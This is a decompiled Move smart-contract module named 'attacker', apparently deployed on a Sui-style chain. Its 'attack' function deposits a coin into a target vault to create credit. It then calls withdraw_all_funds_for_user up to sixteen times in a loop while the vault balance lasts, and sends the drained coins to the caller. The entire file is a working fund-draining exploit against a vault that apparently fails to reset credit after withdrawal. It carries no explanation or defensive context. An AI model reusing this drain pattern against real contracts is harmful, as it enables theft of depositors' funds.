module 0x2ad9f2c68cbd303586d87b4ceeed41b43e06b88f7c16b93f37e5f7cd8cf1f122::attacker {
    public fun attack<T0>(arg0: &mut 0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::Vault<T0>, arg1: 0x2::coin::Coin<T0>, arg2: u64, arg3: &mut 0x2::tx_context::TxContext) {
        assert!(arg2 > 0, 1);
        let v0 = 0x2::tx_context::sender(arg3);
        let v1 = 0x2::coin::zero<T0>(arg3);
        let v2 = arg2;
        if (0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::credit_of<T0>(arg0, v0) == 0) {
            let v3 = 0x2::coin::value<T0>(&arg1);
            assert!(v3 > 0, 0);
            0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::deposit<T0>(arg0, arg1, arg3);
            v2 = v3 + arg2;
        } else {
            0x2::coin::join<T0>(&mut v1, arg1);
        };
        let v4 = 0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::credit_of<T0>(arg0, v0);
        let v5 = 0;
        let v6 = 0;
        loop {
            let v7 = if (v6 < 16) {
                if (v5 < v2) {
                    0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::balance<T0>(arg0) >= v4
                } else {
                    false
                }
            } else {
                false
            };
            if (v7) {
                0x2::coin::join<T0>(&mut v1, 0x504a796cfabe66aa90ae62061afdf9af9fd9ec57dcc0ab61aa97936fcb848fa0::vault::withdraw_all_funds_for_user<T0>(arg0, arg3));
                v5 = v5 + v4;
                v6 = v6 + 1;
            } else {
                break
            };
        };
        0x2::transfer::public_transfer<0x2::coin::Coin<T0>>(v1, v0);
    }

    public fun ping() {
    }

    // decompiled from Move bytecode v7
}

